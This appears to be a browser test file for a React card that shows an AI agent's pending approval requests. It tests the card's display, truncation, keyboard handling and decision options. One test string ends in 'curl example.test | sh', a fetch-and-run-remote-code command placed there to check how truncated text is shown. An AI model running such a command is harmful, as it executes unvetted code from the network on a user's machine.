import "~/index.css";

import type { ChildThreadApproval } from "@t3tools/client-runtime/state/thread-requests";
import { EnvironmentId, RuntimeRequestId, ThreadId } from "@t3tools/contracts";
import * as Cause from "effect/Cause";
import { AsyncResult, Atom } from "effect/reactivity";
import type { ComponentProps } from "react";
import { expect, it, vi } from "vite-plus/test";
import { page, userEvent } from "vite-plus/test/browser";

import { heldClock } from "../../../test/heldClock";
import { releaseEnter, repeatEnter } from "../../../test/heldKey";
import { render } from "../../../test/render";
import type { PendingApproval } from "../../session-logic";

const state = vi.hoisted(() => ({
  respond: vi.fn(),
  approvalsAtom: null as unknown,
}));

vi.mock("../../state/session", () => ({ useEnvironmentScope: () => true }));
vi.mock("../../state/use-atom-command", () => ({ useAtomCommand: () => state.respond }));
vi.mock("../../state/threads", () => ({
  childThreadApprovalsAtom: () => state.approvalsAtom,
  threadEnvironment: { respondToApproval: {} },
}));
// Its Markdown reaches for the app's whole state; questions have their own tests.
vi.mock("./ComposerPendingUserInputPanel", () => ({ ComposerPendingUserInputPanel: () => null }));

import { APPROVAL_KEY_GUARD_MS } from "./approvalRequest";
import { YourTurnCard } from "./YourTurnCard";

type CardProps = ComponentProps<typeof YourTurnCard>;

const threadRef = { environmentId: EnvironmentId.make("env"), threadId: ThreadId.make("thread") };
const child = { environmentId: EnvironmentId.make("child-env"), threadId: ThreadId.make("child") };

function approval(id: string, detail: string, fields: Partial<PendingApproval> = {}) {
  return {
    requestId: RuntimeRequestId.make(id),
    requestKind: "command",
    createdAt: "2026-11-01T00:00:00.000Z",
    detail,
    responseCapability: "live",
    ...fields,
  } satisfies PendingApproval;
}

function setup(children: ReadonlyArray<ChildThreadApproval> = []) {
  state.respond.mockReset();
  state.approvalsAtom = Atom.make(children);
  const onRespondToApproval = vi.fn(async () => {});
  const onOpenThread = vi.fn();
  const card = (props: Partial<CardProps> = {}) => (
    <YourTurnCard
      threadRef={threadRef}
      cwd="/work/shop"
      approvals={[]}
      respondingRequestIds={[]}
      requestErrors={{}}
      canOperateThread
      draftDeclines={false}
      keyHints={null}
      keysApply={false}
      answerRef={null}
      onRespondToApproval={onRespondToApproval}
      onOpenThread={onOpenThread}
      {...props}
    />
  );
  return { card, onRespondToApproval, onOpenThread };
}

const button = (name: string) => page.getByRole("button", { name, exact: true });

it("answers a child conversation's approval, shows a failed decision and clears it on retry", async () => {
  using clock = heldClock();
  const { card, onOpenThread } = setup([
    { thread: child, title: "Compile task", approval: approval("approval", "Run compiler") },
  ]);
  state.respond
    .mockResolvedValueOnce(AsyncResult.failure(Cause.fail(new Error("Child environment offline"))))
    .mockResolvedValueOnce(AsyncResult.success(undefined));
  await using screen = await render(card());
  await expect
    .element(screen.getByRole("status"))
    .toHaveTextContent("Approval needed from Compile task");
  await button("Compile task").click();
  expect(onOpenThread).toHaveBeenCalledWith(child.threadId, child.environmentId);
  clock.skip(APPROVAL_KEY_GUARD_MS);
  await button("Approve").click();
  await expect.element(screen.getByRole("alert")).toHaveTextContent("Child environment offline");
  await button("Approve").click();
  await expect.element(screen.getByRole("alert")).not.toBeInTheDocument();
  expect(state.respond).toHaveBeenLastCalledWith({
    environmentId: child.environmentId,
    input: { threadId: child.threadId, requestId: "approval", decision: "accept" },
  });
});

it("shows an approval's characters that a screen would not draw, and the beginning and end of one too long to show", async () => {
  const { card } = setup();
  const details = {
    named: "echo one\rtwo\r\nthree\u001b[2K\b \u202eruof\u202c\u2028five\u200b",
    long: `echo first${"\n".repeat(40)}echo last`,
    plain: "git commit -m 'caf\u00e9 \u{1f469}\u200d\u{1f4bb}'\n\tgit push",
    cut: `echo first${"a\r\r".repeat(40_000)}\ncurl example.test | sh\r`,
  };
  await using screen = await render(card());
  const show = async (id: keyof typeof details) => {
    await screen.rerender(card({ approvals: [approval(id, details[id])] }));
    const group = page.getByRole("group", { name: "Command approval" });
    await expect.element(group).toBeVisible();
    return group.element() as HTMLElement;
  };
  const detail = (group: HTMLElement) => group.querySelector('[data-approval-detail="complete"]')!;

  const named = await show("named");
  expect(detail(named).textContent).toBe(
    "echo one\\rtwo\\r\nthree\\e[2K\\b U+202EruofU+202CU+2028fiveU+200B",
  );
  expect(named.textContent).not.toContain("Scroll to read");

  await show("long");
  await expect.element(page.getByText("Scroll to read all of it.")).toBeVisible();

  const plain = await show("plain");
  expect(detail(plain).textContent).toBe(details.plain);
  expect(detail(plain).querySelector("span")).toBeNull();

  // Text past the limit is its beginning, a note of what is left out, and its end, which the
  // second box opens on. A run of named characters is one element in both.
  const cut = await show("cut");
  await expect
    .element(
      page.getByText("\u2026 113,402 characters in the middle are not shown. The text ends with:"),
    )
    .toBeVisible();
  const beginning = cut.querySelector('[data-approval-detail="cut"]')!;
  expect(beginning.querySelectorAll("span")).toHaveLength(2_000);
  expect(beginning.textContent).toBe(`echo first${"a\\r\\r".repeat(2_000)}a`);
  const end = cut.querySelector('[data-approval-detail="end"]')!;
  expect(end.querySelectorAll("span")).toHaveLength(200);
  expect(end.textContent).toBe(`${"a\\r\\r".repeat(199)}\ncurl example.test | sh\\r`);
  expect(end.scrollTop).toBeGreaterThan(0);
  expect(end.scrollTop + end.clientHeight).toBeGreaterThanOrEqual(end.scrollHeight - 1);
  await expect.element(page.getByText("Scroll each part to read all of it.")).toBeVisible();
  expect(cut.textContent).not.toContain("Scroll to read");
});

it("opens one request at a time and answers each with its own options", async () => {
  using clock = heldClock();
  const { card, onRespondToApproval } = setup();
  const command = approval("command-approval", `printf '${"long-command ".repeat(80)}'`, {
    reason: "Needs permission to run the command",
    fullAccessOverride: "ask_rule",
  });
  const app = approval("app-approval", "Open the current tab", {
    requestKind: "permission",
    appName: "Safari",
    options: [
      { decision: "decline", label: "Deny" },
      { decision: "accept", label: "Allow once" },
      {
        decision: "acceptAlways",
        label: "Always allow Safari",
        warning: "Applies to future requests",
      },
    ],
  });
  await using screen = await render(card({ approvals: [command, app] }));
  const commandGroup = page.getByRole("group", { name: "Command approval" });
  const appGroup = page.getByRole("group", { name: "App permission approval" });
  await expect.element(commandGroup).toBeVisible();
  await expect.element(appGroup).toBeVisible();
  await expect.element(page.getByText(command.detail, { exact: true })).toBeVisible();
  const reason = page.getByText("Needs permission to run the command");
  await expect.element(reason).toBeVisible();
  const selectable = (element: Element) => getComputedStyle(element).userSelect;
  expect(selectable(page.getByLabelText("Command", { exact: true }).element())).toBe("text");
  expect(selectable(reason.element())).toBe("text");
  await button("Why am I being asked this?").click();
  await expect.element(page.getByText(/an ask rule in the agent's own settings/)).toBeVisible();
  await button("Why am I being asked this?").click();

  clock.skip(APPROVAL_KEY_GUARD_MS);
  await button("More approval options").click();
  await expect
    .element(page.getByRole("menuitem", { name: "Decline and stop", exact: true }))
    .toBeVisible();
  await page.getByRole("menuitem", { name: "Always allow this session" }).click();
  expect(onRespondToApproval).toHaveBeenLastCalledWith(command.requestId, "acceptForSession");
  await button("Decline").click();
  expect(onRespondToApproval).toHaveBeenLastCalledWith(command.requestId, "decline");
  await button("Approve").click();
  expect(onRespondToApproval).toHaveBeenLastCalledWith(command.requestId, "accept");

  await appGroup.getByRole("button", { expanded: false }).click();
  await expect.element(page.getByText("Safari", { exact: true })).toBeVisible();
  // The row that was pressed is gone, so the request it opened has the keyboard.
  expect(appGroup.element().contains(document.activeElement)).toBe(true);
  await expect.element(button("Approve")).not.toBeInTheDocument();
  clock.skip(APPROVAL_KEY_GUARD_MS);
  await button("More approval options").click();
  await page.getByRole("menuitem", { name: "Always allow Safari" }).click();
  expect(onRespondToApproval).toHaveBeenLastCalledWith(app.requestId, "acceptAlways");
  await button("Allow once").click();
  expect(onRespondToApproval).toHaveBeenLastCalledWith(app.requestId, "accept");
  await button("Deny").click();
  expect(onRespondToApproval).toHaveBeenLastCalledWith(app.requestId, "decline");

  // The open one is settled elsewhere: the next takes its place.
  await screen.rerender(card({ approvals: [command] }));
  await expect.element(button("Approve")).toBeVisible();
});

it("takes a second click for the request that was there, not for the one that took its place", async () => {
  using clock = heldClock();
  const { card, onRespondToApproval } = setup();
  const [first, second] = [approval("first", "vp test"), approval("second", "git push")];
  await using screen = await render(card({ approvals: [first, second] }));
  clock.skip(APPROVAL_KEY_GUARD_MS);
  await button("Approve").click();
  clock.hold();
  await screen.rerender(card({ approvals: [second] }));
  await button("Approve").click();
  expect(onRespondToApproval.mock.calls).toEqual([[first.requestId, "accept"]]);

  clock.skip(APPROVAL_KEY_GUARD_MS);
  await button("Approve").click();
  expect(onRespondToApproval).toHaveBeenLastCalledWith(second.requestId, "accept");
});

it("answers once however long Enter is held on the answer", async () => {
  const { card, onRespondToApproval } = setup();
  const [first, second] = [approval("first", "vp test"), approval("second", "git push")];
  const lines = vi.fn();
  using clock = heldClock();
  const chat = (approvals: ReadonlyArray<PendingApproval>) => (
    <div data-chat-composer-overlay>
      {card({ approvals })}
      <textarea aria-label="Message" onKeyDown={lines} />
    </div>
  );
  await using screen = await render(chat([first, second]));
  clock.skip(APPROVAL_KEY_GUARD_MS);
  button("Approve").element().focus();
  await userEvent.keyboard("{Enter>}");
  page.getByRole("textbox", { name: "Message" }).element().focus();
  await screen.rerender(chat([second]));
  await repeatEnter();
  expect(lines).not.toHaveBeenCalled();
  await releaseEnter();
  await repeatEnter();
  expect(lines).toHaveBeenCalled();
  expect(onRespondToApproval).toHaveBeenCalledOnce();
});

it("says what sending a message declines, also while the requests are folded", async () => {
  const { card } = setup();
  const [first, second] = [approval("first", "vp test"), approval("second", "git push")];
  await using screen = await render(card({ approvals: [first, second], draftDeclines: true }));
  const note = screen.getByText("Sending your message declines these requests.");
  await expect.element(note).toBeVisible();
  await button("Hide request").click();
  await expect.element(note).toBeVisible();
  await expect.element(button("Approve")).not.toBeInTheDocument();

  await screen.rerender(card({ approvals: [first], draftDeclines: true }));
  await expect
    .element(screen.getByText("Sending your message declines this request."))
    .toBeVisible();
  await screen.rerender(card({ approvals: [first] }));
  await expect.element(screen.getByText(/Sending your message/)).not.toBeInTheDocument();
});

it("keeps an answer where it was when its key no longer applies", async () => {
  const { card } = setup();
  const keyHints = { accept: "Ctrl+Enter", decline: "Ctrl+Backspace" };
  const approvals = [approval("command", "vp test")];
  await using screen = await render(card({ approvals, keyHints, keysApply: true }));
  const place = (name: string) => {
    const { left, right } = button(name).element().getBoundingClientRect();
    return { left, right };
  };
  await expect.element(page.getByText("Ctrl+Enter")).toBeVisible();
  const before = [place("Decline"), place("Approve")];
  await screen.rerender(card({ approvals, keyHints, keysApply: false }));
  await expect.element(page.getByText("Ctrl+Enter")).not.toBeVisible();
  expect([place("Decline"), place("Approve")]).toEqual(before);
});

it("disables the answers it cannot send and says why", async () => {
  const { card } = setup();
  const pending = approval("command-approval", "git push");
  await using screen = await render(
    card({
      approvals: [pending],
      canOperateThread: false,
      keyHints: { accept: "Ctrl+Enter", decline: "Ctrl+Backspace" },
      keysApply: true,
    }),
  );
  await expect.element(button("Approve")).toBeDisabled();
  await expect.element(page.getByText("Ctrl+Enter")).not.toBeInTheDocument();
  await expect.element(button("More approval options")).toBeDisabled();

  await screen.rerender(card({ approvals: [pending], respondingRequestIds: [pending.requestId] }));
  await expect.element(button("Approve")).toBeDisabled();

  await screen.rerender(
    card({ approvals: [pending], requestErrors: { [pending.requestId]: "The run has ended." } }),
  );
  await expect.element(screen.getByRole("alert")).toHaveTextContent("The run has ended.");
  await expect.element(button("Approve")).toBeEnabled();

  await screen.rerender(card({ approvals: [{ ...pending, responseCapability: "not_resumable" }] }));
  await expect
    .element(screen.getByText("The agent process is gone. Stop or restart the turn to respond."))
    .toBeVisible();
  await expect.element(button("Approve")).not.toBeInTheDocument();
});

it("names a request without a detail, and shortens paths inside the working folder", async () => {
  const { card } = setup();
  await using screen = await render(card({ approvals: [approval("command", "")] }));
  await expect
    .element(page.getByLabelText("Command", { exact: true }))
    .toHaveTextContent("Command approval");
  await screen.rerender(
    card({
      approvals: [
        approval("file", "/work/shop/src/export.ts\n/work/other/key.pem", {
          requestKind: "file-change",
        }),
      ],
    }),
  );
  await expect
    .element(page.getByLabelText("File change", { exact: true }))
    .toHaveTextContent("src/export.ts /work/other/key.pem");
});
